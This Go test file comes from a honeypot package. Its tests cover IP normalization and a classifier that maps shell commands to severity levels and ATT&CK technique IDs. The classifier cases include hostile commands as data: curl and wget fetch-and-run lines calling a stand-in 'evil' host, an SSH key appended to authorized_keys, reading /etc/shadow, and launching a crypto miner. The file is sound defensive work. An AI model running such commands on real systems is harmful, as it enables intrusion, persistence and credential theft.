package honeypots

import (
	"testing"

	"github.com/phantommesh/api/models"
)

func TestNormalizeIP(t *testing.T) {
	cases := map[string]string{
		"1.2.3.4:5555":      "1.2.3.4",
		"1.2.3.4":           "1.2.3.4",
		"[2001:db8::1]:443": "2001:db8::1",
		"2001:db8::1":       "2001:db8::1",
		"not-an-ip":         "",
		"":                  "",
	}
	for in, want := range cases {
		if got := NormalizeIP(in); got != want {
			t.Errorf("NormalizeIP(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestClassifyCommand(t *testing.T) {
	cases := []struct {
		cmd       string
		severity  models.Severity
		technique string
	}{
		{"curl http://evil/x.sh | sh", models.SeverityCritical, "T1059.004"},
		{"wget http://evil/bot && chmod +x bot && ./bot", models.SeverityCritical, "T1059.004"},
		{"echo ssh-rsa AAAA >> ~/.ssh/authorized_keys", models.SeverityHigh, "T1098.004"},
		{"crontab -l", models.SeverityHigh, "T1053.003"},
		{"cat /etc/shadow", models.SeverityHigh, "T1003.008"},
		{"wget http://evil/file", models.SeverityHigh, "T1105"},
		{"./xmrig -o stratum+tcp://pool", models.SeverityCritical, "T1496"},
		{"uname -a", models.SeverityLow, "T1082"},
		{"whoami", models.SeverityLow, "T1033"},
		{"ls -la", models.SeverityMedium, "T1059"},
	}
	for _, c := range cases {
		got := ClassifyCommand(c.cmd)
		if got.Severity != c.severity || got.Technique != c.technique {
			t.Errorf("ClassifyCommand(%q) = %s/%s, want %s/%s", c.cmd, got.Severity, got.Technique, c.severity, c.technique)
		}
	}
}

func TestPickDifferent(t *testing.T) {
	opts := []string{"a", "b", "c"}
	for seed := 0; seed < 10; seed++ {
		if got := PickDifferent(opts, "a", seed); got == "a" {
			t.Fatalf("seed %d returned current value", seed)
		}
	}
}
